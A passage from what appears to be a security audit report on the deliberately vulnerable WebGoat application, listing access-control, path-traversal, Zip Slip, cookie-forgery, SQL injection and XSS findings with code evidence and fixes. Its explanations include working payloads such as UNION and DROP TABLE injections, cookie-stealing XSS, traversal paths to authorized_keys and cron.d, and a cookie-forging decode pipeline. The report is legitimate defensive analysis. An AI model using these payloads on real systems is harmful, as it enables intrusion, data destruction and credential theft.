  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
```
- **Explanation**: The same handler is mapped to the admin-only path `access-control/users-admin-fix`, but — unlike the `GET` handler `usersFixed()` — it performs **no** `isAdmin()` check at all. Any low-privileged (or, depending on filter config, unauthenticated) client can simply issue `POST /WebGoat/access-control/users-admin-fix` with a JSON body and have the record persisted. This completely defeats the “fixed” endpoint’s authorization model: the access control is enforced only on the HTTP method/path combination, so switching to POST bypasses it. Impact: unauthorized creation/modification of accounts, i.e. broken function-level access control on a state-changing administrative operation.

### [CRITICAL] Mass Assignment on `@RequestBody User` Allows Granting Admin Flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-915
- **Evidence**:
```java
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
```
- **Explanation**: The entity is bound directly from the request body with no whitelist of settable fields, and no server-side assignment of the privileged attributes. An attacker posts e.g. `{"username":"pwn","password":"x","admin":true}` (and can even set `id`) and the repository persists the object exactly as supplied. Combined with the missing authorization above, this is a direct path to privilege escalation: create a new administrator account (or overwrite/impersonate an existing username such as the built-in admin account) and then log in with the attacker-chosen password.

### [HIGH] Broken Access Control – Full User Directory with Password Hashes Exposed to Any Caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862
- **Evidence**:
```java
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }

  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: Both endpoints return **every** user record — usernames, names, the `admin` flag and the derived password digest — with no ownership, role, or session check (contrast with `usersFixed()`, which verifies `isAdmin()`). Any authenticated (or, if the URL is not behind the login filter, anonymous) user can enumerate the whole account population via the HTML view or the JSON service and harvest the credential material for offline cracking, then use the disclosed `admin` flag to target the most valuable account. This is classic missing function-level access control plus sensitive-data exposure (CWE-200).

### [MEDIUM] Hard-Coded, Application-Wide Password Salt Shared by All Users
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-321
- **Evidence**:
```java
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_ADMIN;
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_SIMPLE;
...
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
            .map(user -> new DisplayUser(user, PASSWORD_SALT_ADMIN))
```
- **Explanation**: Passwords are digested with a compile-time constant salt taken from the source tree instead of a unique, random per-user salt. Because the salt is static and published in the (open-source) application, it provides no protection against rainbow/brute-force tables: two users with the same password produce identical digests (allowing correlation and credential-stuffing across accounts), and a single precomputed dictionary against the known salt recovers all passwords at once. The digests are also handed to clients by the endpoints above, so an attacker only needs one read of `GET /access-control/users` to start cracking. A modern adaptive KDF (bcrypt/argon2/scrypt with a per-user salt) should be used and password digests must never be returned in any response.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19`
- **CWE**: CWE-601
- **Evidence**:
```java
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is concatenated directly into the `"redirect:"` view name without any allow‑list, prefix check, or resolution against a known set of targets. Spring's `RedirectView` issues an HTTP 302 with the attacker‑controlled value in the `Location` header, so links such as `/OpenRedirect/realRedirect?url=https://evil.example/` (or the protocol‑relative form `?url=//evil.example/`, which browsers resolve against the WebGoat host) send the victim to an arbitrary external site while the URL still shows the trusted application origin. An attacker can weaponize this in phishing campaigns (a landing page on the real domain that immediately forwards to a credential‑harvesting site), and can chain it with any OAuth/social‑login or logout flow that trusts the domain, leading to credential/token theft and cache‑poisoning/amplification attacks. Because the endpoint is a plain `@Controller` mapping with no authentication or lesson‑scoring check, it is reachable by any client that can reach the application.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
    File uploadDirectory = cleanupAndCreateDirectoryForUser(username);

    try {
      var uploadedFile = new File(uploadDirectory, fullName);
      uploadedFile.createNewFile();
      FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken verbatim from the request and is concatenated into the destination path with no canonicalization, normalization, or containment check before the file is created and written (`FileCopyUtils.copy` overwrites existing files too). An attacker supplies a value such as `../../../../../../home/webgoat/.ssh/authorized_keys`, `.../../../tmp/pwned.sh`, or `../victim/profile.jpg`. The canonical path is only inspected *afterwards* (`attemptWasMade` / `solvedIt`) purely to grade the exercise — the write has already happened by that point. Impact: arbitrary file creation/overwrite anywhere the JVM process has write access, which typically leads to remote code execution (webshell/JSP drop, cron job, startup script, `authorized_keys`, overwrite of application configuration), and cross-tenant impact by writing into other users' profile directories (`../<victim>/…`), whose content is later served back to that user by `getProfilePictureAsBase64`.

### [LOW] Absolute server filesystem path disclosed in assignment feedback
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
        return informationMessage(this)
            .feedback("path-traversal-profile-updated")
            .feedbackArgs(uploadedFile.getAbsoluteFile())
            .build();
```
- **Explanation**: The response echoes back the absolute path of the file that was just created (the same occurs at line 92 via `uploadedFile.getCanonicalPath()`), exposing the deployment's real filesystem layout (`webGoatHomeDirectory`, container paths, user home layout). Combined with the traversal above, this gives the attacker the exact base path needed to build a working `../` payload, and the same path string is rendered into the lesson page for any user, aiding further attacks such as targeted file overwrite or local file inclusion.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal bypass via blacklist filter (`replace("../", "")`)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFileFix") MultipartFile file,
        @RequestParam(value = "fullNameFix", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
    }
```
- **Explanation**: The "fix" attempts to block directory traversal by stripping the literal substring `../` from the user supplied `fullName`, which is then used by `ProfileUploadBase.execute(...)` to build a filesystem path for the uploaded profile data. `String.replace` is a single, non-overlapping, left-to-right scan, so it does not re-check the result it produces; any payload that reconstructs `../` after one pass survives intact:
  - `....//` → the inner `../` (chars 3–5) is removed, leaving `..` + `/` = `../`
  - `..../..//..../` and similar nestings multiply the surviving `../` segments, so arbitrarily many traversal levels can be injected with a single request.
  - Backslash variants (`..\`, e.g. `....\`) are not filtered at all, which is sufficient when the path is later resolved/normalized on Windows or joined with `File.separator`-based logic.

  Because the filter is applied only once and only to a fixed literal, an authenticated attacker can escape the intended WebGoat home/profile directory and cause the server to write the uploaded picture/profile content to an arbitrary path (overwriting other users' profile files, application data, or configuration files writable by the process user), or subsequently read that content back through `GET /PathTraversal/profile-picture-fix`. The correct control is canonicalization plus containment checking — e.g. resolve the value against the base directory, call `normalize()`/`toRealPath()`, and verify the result `startsWith(baseDirectory)` — or a strict allow‑list (e.g. `[A-Za-z0-9 _-]+`) on the full name, rather than a bypassable deny-list.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via blacklist bypass (URL-encoded sequences) allows arbitrary file read

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```java
    var queryParams = request.getQueryString();
    if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
      return ResponseEntity.badRequest()
          .body("Illegal characters are not allowed in the query params");
    }
    try {
      var id = request.getParameter("id");
      var catPicture =
          new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The "protection" is a blacklist applied to `HttpServletRequest.getQueryString()`, which returns the **raw, still percent-encoded** query string. `request.getParameter("id")`, on the other hand, returns the **URL-decoded** value. An attacker therefore simply percent-encodes the traversal tokens and the filter never sees them, e.g. `GET /WebGoat/PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret.jpg` (or `..%2f`, `..%5c` on Windows, `%2e%2e/`, etc.). The decoded value is then concatenated into `new File(catPicturesDirectory, id + ".jpg")` with no canonicalization (`getCanonicalPath()`), no `toPath().normalize().startsWith(base)` check, and no allow-list of file names. `FileCopyUtils.copyToByteArray(catPicture)` then returns the contents of any `.jpg` file reachable by escaping the `cats` directory (the secret file is returned raw when its name matches, everything else base64-encoded), and combined with the directory-listing branch below it also allows enumeration. Impact: disclosure of files outside the intended upload directory (secrets, other users' data with a `.jpg` extension) and disclosure of the filesystem layout.

### [MEDIUM] Information exposure: filesystem directory listing returned to the client

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-200
- **Evidence**:
```java
      return ResponseEntity.status(HttpStatus.NOT_FOUND)
          .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
          .body(
              StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                  .getBytes());
```
- **Explanation**: When the requested file does not exist, the handler enumerates the *parent directory of the attacker-supplied path* and returns every entry name in the response body. Because the path is fully attacker-controlled (and the traversal filter is bypassable as shown above, e.g. `?id=%2e%2e%2f%2e%2e%2fetc%2fprobe` resolves the parent to the server's configuration directory), an unauthenticated attacker can walk the server filesystem and harvest file names (config files, other lesson secrets, backup files). Even without traversal it leaks the internal contents of the `cats` directory and the absolute-path context, which is unnecessary reconnaissance data for a "random picture" endpoint.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [CRITICAL] Zip Slip – arbitrary file write via unsanitized zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
      ZipFile zip = new ZipFile(uploadedZipFile.toFile());
      Enumeration<? extends ZipEntry> entries = zip.entries();
      while (entries.hasMoreElements()) {
        ZipEntry e = entries.nextElement();
        File f = new File(tmpZipDirectory.toFile(), e.getName());
        InputStream is = zip.getInputStream(e);
        Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
      }
```
- **Explanation**: The entry name taken from the attacker-supplied archive (`e.getName()`) is concatenated directly onto the extraction base directory with `new File(base, name)` and no canonicalization/containment check is performed. An attacker crafts a zip whose entry is named `../../../../etc/cron.d/pwned` (or `../victim/profile.jpg`, `../../../opt/webgoat/config/application.properties`, …). `new File()`/`Files.copy()` happily resolve the `..` segments, so `Files.copy(..., REPLACE_EXISTING)` writes attacker-controlled bytes **anywhere the JVM user can write**, escaping `tmpZipDirectory`. Impact: overwrite arbitrary files — e.g. the target user's profile picture (the exact goal of this lesson), application/JAR/config files, startup scripts, `~/.ssh/authorized_keys`, or a scheduled job/webshell path — leading to data tampering, denial of service and frequently to remote code execution. The `.zip` extension check in `uploadFileHandler` does nothing to prevent this. The fix is to normalize the resolved path and verify it starts with the normalized target directory (e.g. `f.getCanonicalPath().startsWith(tmpDir.toRealPath())`) or use a safe extraction helper.

### [MEDIUM] Client-supplied multipart filename used unsanitized in path resolution
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
        var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
        FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `MultipartFile.getOriginalFilename()` returns the raw `filename` value from the attacker-controlled `Content-Disposition` header (containers/Spring do not reliably strip directory components). A value such as `../../../../tmp/evil.zip` or an absolute path makes `Path.resolve()` escape `tmpZipDirectory`, and `FileCopyUtils.copy` writes the uploaded bytes to that location. This lets an authenticated attacker plant/overwrite files outside the intended temp directory (staging payloads for later inclusion, clobbering other users' data, or filling the filesystem). Only the last path segment's suffix is validated (`.zip`) in `uploadFileHandler`, which is trivially satisfied. Sanitize with `StringUtils.getFilename()` / `Paths.get(name).getFileName()` and re-validate the canonical target path.

### [LOW] Internal exception message reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:86`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (IOException e) {
        return failed(this).output(e.getMessage()).build();
      }
```
- **Explanation**: The raw `IOException` message is returned in the JSON response body. Because the upload path is attacker-influenced (traversal in both the multipart filename and the zip entry names), exceptions such as `NoSuchFileException`, `AccessDeniedException`, `FileSystemException` or `ZipException` disclose absolute server filesystem paths, the temp directory location, the JVM user and OS details. That information materially assists the Zip Slip exploitation above and other file-handling attacks. Return a generic error message and log the details server-side.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication based on a forgeable, unsigned “spoof_auth” cookie (privilege escalation)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-347
- **Evidence**:
```java
      String authPassword = users.getOrDefault(lowerCasedUsername, "");
      if (!authPassword.isBlank() && authPassword.equals(password)) {
        String newCookieValue = EncDec.encode(lowerCasedUsername);
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
```
and

```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
```
- **Explanation**: The entire server-side identity decision in `cookieLoginFlow()` is derived from a client-supplied cookie that only passes through a reversible obfuscation/encoding step (`EncDec`). There is no HMAC/signature, no server-side session store, and no comparison against any issued-token record — the server simply decodes whatever the client sends and trusts the resulting username (`users.containsKey(cookieUsername)`). `EncDec` is a well-known trivially reversible encoding (not encryption), so an attacker only needs to know/derive the encoding to mint a `spoof_auth` cookie containing any username in the `users` map (`admin`, `webgoat`, `tom`). This yields full authentication bypass / account impersonation without knowing any password — line 96–98 even confirms `tom` as the “successful” attack. Impact: complete loss of authentication for every account in the map, including the administrative account.

### [MEDIUM] Hard-coded user credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid account credentials — including the administrator account with the trivial password `admin` — are compiled into the application. Anyone with access to the source, the build artifacts, or the deployed WAR/JAR (decompilation of the classes, or the public repository) can log in directly via `/SpoofCookie/login` with `admin/admin` or `tom/apasswordfortom`. These secrets also cannot be rotated without a code change and are frequently reused across environments.

### [MEDIUM] Session/authentication cookie issued without HttpOnly and SameSite attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The `spoof_auth` cookie is the sole bearer of authentication state, yet it is created without `HttpOnly` and without a `SameSite` attribute. Because it is a plain, decodable identifier, any injected script running on the `/WebGoat` scope (or any third-party site, since `SameSite` is unset and the browser default `Lax` still allows cookie inclusion on cross-site top-level GET navigation) can read the cookie via `document.cookie` or have it attached to a forged request, resulting in session/auth token theft and replay. The same omission exists on the cleanup cookie (lines 58–60), which additionally lacks the `Secure` and `Path` restrictions applied to the real cookie.

### [LOW] Internal exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: Any exception thrown while decoding the attacker-controlled cookie is caught broadly (`Exception`) and its raw message is placed into the assignment output, which WebGoat renders in the response body. This leaks internal decoder/library details and arbitrary attacker-influenced text back to the browser, aiding reconnaissance for the cookie-forgery attack described above and, depending on how the framework renders `output`, is an injection vector for HTML into the lesson page.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Client-controllable "spoof cookie" protected only by reversible encoding (no integrity/confidentiality)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    if (encodedValue == null) {
      return null;
    }

    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The "protection" of the value handed to the client is a purely reversible transform: lower-case → append a fixed 10-char SALT → string reverse → hex → Base64. None of these steps is a secret algorithm and none provides a MAC/signature. An attacker who receives a cookie can trivially Base64-decode, hex-decode and reverse the string to recover the plaintext identity (`base64 -d | xxd -r -ps | rev | cut -c1--10`); he does not even need the SALT because `decode()` unconditionally strips exactly `SALT.length()` trailing characters. To forge a cookie he simply reverses the steps for an arbitrary payload (e.g. `admin`) and appends any 10 alphabetic characters to imitate the SALT. The server therefore accepts a completely attacker-chosen identity, giving full authentication/identity spoofing (privilege escalation to any user or role encoded in the cookie). Additionally, `toLowerCase()` means the attacker can normalise casing, bypassing any case-sensitive trust decision made downstream. The correct fix is an authenticated encryption / signed token (e.g. AES-GCM or a JWT/MAC with a server-side key), not obfuscation on data the attacker fully controls.

### [MEDIUM] Sensitive cookie value disclosed in cleartext (Base64/Hex are not encryption)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:56`
- **CWE**: CWE-312
- **Evidence**:
```java
  private static String base64Encode(final String value) {
    return Base64.getEncoder().encodeToString(value.getBytes());
  }
```
- **Explanation**: The final wrapping layer is plain Base64 over hex over a reversed string, i.e. a trivially reversible encoding rather than encryption. Anyone who can observe the cookie (network sniffing without TLS, proxy logs, browser history, XSS-driven `document.cookie` theft, or a user who pastes their cookie) recovers the user identifier immediately with standard tooling. There is no confidentiality property whatsoever for the data stored in this cookie, so any personal/session-relevant value placed in it is exposed in cleartext to every intermediary and to anyone who obtains the cookie value.

### [LOW] Secret SALT generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-330
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The SALT is the only value that even pretends to be a secret, but it is produced by `RandomStringUtils.randomAlphabetic`, which in commons-lang3 draws from a shared `java.util.Random` (Mersenne Twister seeded from `System.nanoTime()`), not from a `SecureRandom`. An attacker who can observe a few outputs of the same PRNG elsewhere in the JVM (or who simply brute-forces the 52^10 but time-predictable seed space) can recover the internal state and recover this SALT. Because the SALT is also a static constant reused for every request and every user, once it is known it becomes a permanent, global forgery key. Combined with the missing MAC (finding above) it still does not make the scheme sound, but the weak seeding additionally allows the secret to be reconstructed rather than merely stripped.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via string concatenation into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:72`
- **CWE**: CWE-89
- **Evidence**:
```java
  public AttackResult injectableQuery(String accountName) {
    String query = "";
    try (Connection connection = dataSource.getConnection()) {
      boolean usedUnion = this.unionQueryChecker(accountName);
      query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

      return executeSqlInjection(connection, query, usedUnion);
```
```java
    ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is taken verbatim from the HTTP POST body (line 44) and concatenated into the SQL string inside single quotes with no escaping, no allow‑listing and no parameter binding. A `Statement` (not a `PreparedStatement`) is then used to execute the assembled string, so any quote the attacker supplies breaks out of the literal and becomes part of the parsed SQL. An attacker can inject e.g. `' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data -- ` to read arbitrary tables (credentials/cookies from `user_system_data` are exactly what the challenge rewards), or use boolean/time‑based payloads (`' or 1=1 -- `, `'||pg_sleep(10)--`) for blind extraction, and DBMS‑specific sub‑queries to dump schema or, depending on the DB account privileges, write files/execute commands. The `unionQueryChecker` regex on line 65 is not a control: it only chooses which hint string is appended to the feedback message and never restricts the executed query. Impact is full read (and potentially write) access to the backing database.

### [MEDIUM] Verbose database error and query disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:90`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (SQLException sqle) {
      return failed(this).output(sqle.getMessage() + YOUR_QUERY_WAS + query).build();
    }
```
- **Explanation**: Raw `SQLException` text plus the fully assembled SQL statement (which embeds the attacker input and reveals table/column names) is returned straight to the caller in the `AttackResult.output` field, and the same is done in the generic `catch (Exception e)` block at line 59. This gives an attacker free, immediate error‑based oracle: by observing DBMS error messages (unknown column, syntax near, type conversion errors, function not found) they can enumerate schema and confirm injection payloads without guessing, which drastically lowers the bar for the injection above. It also discloses internal class names (`this.getClass().getName()`) and application structure to unauthenticated users.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via unparameterized string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
  protected AttackResult injectableQueryAvailability(String action) {
    StringBuilder output = new StringBuilder();
    String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter (line 43, mapped to `POST /SqlInjection/attack10`) is concatenated directly into the SQL string, which is then executed with `Statement.executeQuery`. An attacker fully controls the statement text, e.g. `action_string=' UNION SELECT user_name, user_password, null FROM users_account--` to exfiltrate arbitrary tables, or `action_string='; DROP TABLE access_log--` to destroy/modify data (the lesson logic at lines 66/76/105 even keys its "success" response off the table no longer existing). Because the driver executes whatever is sent, this yields full read/write access to the backing database schema and, depending on DB account privileges, potentially OS-level impact (e.g. `xp_cmdshell`, `CALL` on Java functions). The fix is a `PreparedStatement` with a bound `?` parameter for the `LIKE` value.

### [MEDIUM] Reflected cross-site scripting through unescaped SQL exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
          if (tableExists(connection)) {
            return failed(this)
                .output(
                    "<span class='feedback-negative'>"
                        + e.getMessage()
                        + "</span><br>"
                        + output.toString())
                .build();
```
- **Explanation**: The exception message is concatenated verbatim into HTML that is returned as the response body (`@ResponseBody`) and rendered by the lesson UI. JDBC drivers (H2 in this stack) commonly echo the failing statement — which contains the attacker-supplied `action` value — inside the error text. An attacker can therefore smuggle markup/script through the parameter, e.g. `action_string=' AND 1=1 /*</span><img src=x onerror=alert(document.cookie)>*/`, and have it execute in the victim's browser session. The identical pattern is repeated at line 91 for the connection-level `catch (Exception e)` block. Error details should be sanitized/HTML-escaped (or replaced by a generic message) before being placed in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via unparameterized concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
    protected AttackResult injectableQuery(String login_count, String accountName) {
      String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
      try (Connection connection = dataSource.getConnection()) {
        PreparedStatement query =
            connection.prepareStatement(
                queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
...
        query.setInt(1, count);
```
- **Explanation**: The `userid` request parameter (`@RequestParam String userid`, passed as `accountName`) is concatenated directly into the SQL string, while only `login_count` is bound as a `?` parameter. Because the string is built *before* `prepareStatement`, the injected text becomes part of the parsed SQL, not data. An attacker can supply e.g. `userid=1 OR 1=1` (the intended lesson payload) or, more damagingly, `userid=1; DROP TABLE user_data--`, `userid=1 UNION SELECT ...` to read arbitrary tables/columns from the database, use stacked statements (depending on the driver), or perform blind boolean/time-based extraction of credentials and any other data the lesson DB user can reach. The full result set is then rendered back to the caller via `writeTable`, making data exfiltration trivial.

### [MEDIUM] Reflected HTML/JS injection through echoed query string (XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```
        return failed(this)
            .output(
                "Could not parse: "
                    + login_count
                    + " to a number"
                    + "<br> Your query was: "
                    + queryString.replace("?", login_count))
            .build();
```
- **Explanation**: The server builds `queryString` containing the raw, unsanitized `userid` value and echoes it into the assignment `output`, which the WebGoat UI renders as HTML (note the intentional `<br>` markup, proving the output is treated as HTML, not text). A victim can be lured to submit/POST `userid=<img src=x onerror=...>` or `<script>...</script>`; the payload is reflected into the response page and executes in the victim's browser, enabling session/lesson-state theft, CSRF against other WebGoat endpoints, or defacement. The same unescaped echo occurs at lines 82, 90, 97, 104 and 114.

### [LOW] Sensitive information disclosure via raw database error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```
        return failed(this)
            .output(
                sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
            .build();
```
- **Explanation**: `SQLException.getMessage()` (and `e.getMessage()` at line 112) is returned verbatim to the caller. JDBC driver errors reveal the exact SQL syntax near the error, table/column names, the DBMS product/version and internal paths, giving an attacker a precise oracle for crafting the injection in line 45 and for mapping the backend schema.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via unsanitized request parameters concatenated into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
    String query =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE);
        log(connection, query);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters (`/SqlInjection/attack8`) are concatenated directly into the SQL string and executed through a plain `Statement`. An attacker can break out of the literal (`name=x' OR '1'='1`) and rewrite the query, bypassing the `auth_tan` check and returning every row of `employees` (full table disclosure of names, salaries, etc.). Depending on the JDBC driver / `allowMultiQueries` settings, stacked statements or `UNION SELECT` can be used to read arbitrary tables (users, credentials) or, with a writable DB user, to modify/delete data. The full result set is then rendered back to the attacker via `generateTable`, making this a directly exploitable data-exfiltration primitive. No parameterization, allow-listing, or escaping is applied anywhere.

### [HIGH] Reflected cross-site scripting through unescaped SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }

    } catch (Exception e) {
      return failed(this)
          .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
          .build();
```
